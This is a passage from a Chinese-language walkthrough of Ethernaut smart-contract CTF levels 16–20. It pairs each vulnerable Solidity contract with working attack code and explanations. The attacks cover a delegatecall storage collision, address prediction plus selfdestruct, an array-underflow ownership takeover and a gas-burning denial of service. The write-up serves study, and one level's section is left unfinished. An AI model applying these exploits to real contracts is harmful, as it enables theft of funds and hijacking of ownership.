3.但是我们可以看到setFirstTime委托调用了setTimeSignature，而setTimeSignature又调用了setTime，改变了storedTime的值，根据对齐storage变量来看，改变的storedTime是第一个状态变量，在Preservation里面第一个状态变量是timeZone1Library，也就是说如果我们调用setFirstTime函数将会更新timeZone1Library地址
4.我们可以利用这一点把timeZone1Library变成我们的地址，然后我再在攻击合约里面加入setTime函数，就可以改变合约的所有权
**解题关键**

```solidity
  address public timeZone1Library;
  address public timeZone2Library;

  timeZone1Library = _timeZone1LibraryAddress; 
  timeZone2Library = _timeZone2LibraryAddress; 

  contract LibraryContract {
  uint storedTime;  
  function setTime(uint _time) public {
    storedTime = _time;
  }
}

```

### 心得

1.这道题的解析视频我重复看了很多次而且看了好几个，当时让我疑惑的是为什么改变timeZone1Library变成我们的地址，然后我再在攻击合约里面加入setTime函数，就可以去调用攻击函数的setTime，结果后来我才看到timeZone1Library = _timeZone1LibraryAddress; 这句代码，真的是恍然大悟。

---

# 17.Recovery

**源代码部分**

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract Recovery {

  //generate tokens
  function generateToken(string memory _name, uint256 _initialSupply) public {
    new SimpleToken(_name, msg.sender, _initialSupply);

  }
}

contract SimpleToken {

  string public name;
  mapping (address => uint) public balances;

  // constructor
  constructor(string memory _name, address _creator, uint256 _initialSupply) {
    name = _name;
    balances[_creator] = _initialSupply;
  }

  // collect ether in return for tokens
  receive() external payable {
    balances[msg.sender] = msg.value * 10;
  }

  // allow transfers of tokens
  function transfer(address _to, uint _amount) public { 
    require(balances[msg.sender] >= _amount);
    balances[msg.sender] = balances[msg.sender] - _amount;
    balances[_to] = _amount;
  }

  // clean up after ourselves
  function destroy(address payable _to) public {
    selfdestruct(_to);
  }
}
```

**解决代码**

```solidity
pragma solidity ^0.8;

// 0x8186f965Fb89F4Ca221d2F62d92A6E33a7d4e8c6?
interface ISimpleToken {
    function name() external view returns (string memory);
    function destroy(address to) external;
}

// 0x99CE90aEae1DcFC3A5E0050287e4ea3788799854
interface IRecovery {}

contract Dev {
    function recover(address sender) external pure returns (address) {
        bytes32 hash = keccak256(abi.encodePacked(bytes1(0xd6), bytes1(0x94), sender, bytes1(0x01)));
        address addr = address(uint160(uint256(hash)));
        return addr;
    }
}
```

### 解题思路以及步骤

1.这道题的目的是有一个部署合约，创建者发送了0.01的eth,我们需要去提取到这0.01eth
2.代码里面有destroy函数，当我们调用这个函数的时候，触发销毁函数，将所有的币都转入到我们的账户里面，但是前提是我们需要获得这个账户的地址，所以我们现在的目的就是获得账户的地址然后调用destroy函数即可
3.我们可以计算合约的地址

```solidity
 以太坊的合约地址是通过其创建者的地址，nonce和创建者发送的交易数量来确定的 
 bytes32 hash = keccak256(abi.encodePacked(bytes1(0xd6), bytes1(0x94), sender, bytes1(0x01)));
```

**解题关键**

```solidity
function destroy(address payable _to) public {
    selfdestruct(_to);
  }
```

### 心得

1.学到了合约地址居然是可以计算出来的

---

# 18.MagicNum

**源代码部分**

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract MagicNum {

  address public solver;

  constructor() {}

  function setSolver(address _solver) public {
    solver = _solver;
  }
}

```

**解决代码**

```solidity
pragma solidity ^0.8;

interface IMagicNum {
    function solver() external view returns (address);
    function setSolver(address) external;
}

interface ISolver {
    function whatIsTheMeaningOfLife() external view returns (uint256);
}

contract Hack {
    constructor(IMagicNum target) {
        bytes memory bytecode = hex"69602a60005260206000f3600052600a6016f3";
        address addr;
        assembly {
            // create(value, offset, size)
            addr := create(0, add(bytecode, 0x20), 0x13)
        }
        require(addr != address(0));

        target.setSolver(addr);
    }
}
```

### 解题思路以及步骤

1.这道题的目的是编写一个智能合约可以响应whatIsTheMeaningOfLife()的调用，并返回42，同时合约的代码大小不超过10个操作码
2.这
**解题关键**

```solidity

```

### 心得

---

# 19.Alien Codex

**源代码部分**

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.5.0;

import '../helpers/Ownable-05.sol';

contract AlienCodex is Ownable {

  bool public contact;
  bytes32[] public codex;

  modifier contacted() {
    assert(contact);
    _;
  }

  function makeContact() public {
    contact = true;
  }

  function record(bytes32 _content) contacted public {
    codex.push(_content);
  }

  function retract() contacted public {
    codex.length--;
  }

  function revise(uint i, bytes32 _content) contacted public {
    codex[i] = _content;
  }
}
```

**解决代码**

```solidity
pragma solidity ^0.8;

interface IAlienCodex {
    function owner() external view returns (address);
    function codex(uint256) external view returns (bytes32);
    function retract() external;
    function make_contact() external;
    function revise(uint256 i, bytes32 _content) external;
}

contract Hack {
    /*
    storage
    slot 0 - owner (20 bytes), contact (1 byte)
    slot 1 - length of the array codex

    // slot where array element is stored = keccak256(slot)) + index
    // h = keccak256(1)
    slot h + 0 - codex[0] 
    slot h + 1 - codex[1] 
    slot h + 2 - codex[2] 
    slot h + 3 - codex[3] 

    Find i such that
    slot h + i = slot 0
    h + i = 0 so i = 0 - h
    */
    constructor(IAlienCodex target) {
        target.make_contact();
        target.retract();

        uint256 h = uint256(keccak256(abi.encode(uint256(1))));
        uint256 i;
        unchecked {
            // h + i = 0 = 2**256
            i -= h;
        }

        target.revise(i, bytes32(uint256(uint160(msg.sender))));
        require(target.owner() == msg.sender, "hack failed");
    }
}
```

### 解题思路以及步骤

1.目标是获得该合约的所有权，将owner变成msg.sender,但是我们无法直接访问状态变量owner
2.分析下面这句代码，在0.8之前，solidity可以通过减少数值长度的方式去去除最后一个元素
3.在0.8版本之前，数字会在没有任何错误的情况下发生溢出，意味着如果codex数组长度为0的话，调用retract就会造成下溢的情况发生
4.详细解析和步骤在心得部分
**解题关键**

```solidity
function retract() contacted public {
    codex.length--;
  }

```

### 心得

关于

```solidity

    storage
    slot 0 - owner (20 bytes), contact (1 byte)
    //在最开始的时候，owner为20字节，因为没有超过32字节所有储存在了第0个slot中，下一个是contact它是布尔类型，占一个字节，所以它也会被放在第0个slot中

    slot 1 - length of the array codex
    // slot 1中放入的是名字为codex的32字节的数组，对于数组，他会声明数组的地方储存数组的长度，所以这里会放入数组codex的名称

   slot where array element is stored = keccak256(slot)) + index
   // 数组元素实际上储存是从keccak256开始，这个位置是数组声明的哈希地址 
    // h = keccak256(1)
    slot h + 0 - codex[0] 
    slot h + 1 - codex[1] 
    slot h + 2 - codex[2] 
    slot h + 3 - codex[3] 

    ····
    slot h + 2**256 -1   - codex[2**256-1]
    在智能合约中有，2**256个状态槽，然后codex占用了2**256个槽，但是我们已经使用过其中的两个了即solt0和solt1这两个，这意味着有一些状态槽点部分不得不与solt0和solt1相互重叠

    Find i such that
    slot h + i = slot 0
    h + i = 0 so i = 0 - h
    //所以，如果我们能够找到一个索引i,使得slot H+i重叠到slot0,那么我们就可以覆盖

```

的状态变量的变化的一些理解，在注解里面

---

# 20.Denial

**源代码部分**

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;
contract Denial {

    address public partner; // withdrawal partner - pay the gas, split the withdraw
    address public constant owner = address(0xA9E);
    uint timeLastWithdrawn;
    mapping(address => uint) withdrawPartnerBalances; // keep track of partners balances

    function setWithdrawPartner(address _partner) public {
        partner = _partner;
    }

    // withdraw 1% to recipient and 1% to owner
    function withdraw() public {
        uint amountToSend = address(this).balance / 100;
        // perform a call without checking return
        // The recipient can revert, the owner will still get their share
        partner.call{value:amountToSend}("");
        payable(owner).transfer(amountToSend);
        // keep track of last withdrawal time
        timeLastWithdrawn = block.timestamp;
        withdrawPartnerBalances[partner] +=  amountToSend;
    }

    // allow deposit of funds
    receive() external payable {}

    // convenience function
    function contractBalance() public view returns (uint) {
        return address(this).balance;
    }
}

```

**解决代码**

```solidity
pragma solidity ^0.8;

interface IDenial {
    function setWithdrawPartner(address) external;
}

contract Hack {
    constructor(IDenial target) {
        target.setWithdrawPartner(address(this));
    }

    fallback() external payable {
        // Burn all gas - same as assert(false) in Solidity < 0.8
        assembly {
            invalid()
        }
    }
}
```

### 解题思路以及步骤

1.在这道题中我们需要拒绝所合同的所以者，然后调用withdraw取出资金
2.在下面这两句代码里面我们可以看到，先将发送的金额给partner，然后将相同的金额发送给所以者，我们需要想办法不让代码实现，这样就可以完成我们的功能了，
3.当有人在调用withdraw函数时，会触发Hack里面的fallback函数，仔细看第一句代码，没有检查call函数是否调用成功，即时没有成功，也不会影响下面的代码的执行，
4.我们通过将所有的gas全部被消耗，这样就会拒绝下面的代码的执行
**解题关键**

```solidity
  partner.call{value:amzuntToSend}("");
   payable(owner).transfer(amountToSend);
```

### 心得

1.获得一个新的思路就是在没有检查执行是否成功的时候，可以通过将所以的gas全部消耗完来实现代码的不执行。

---
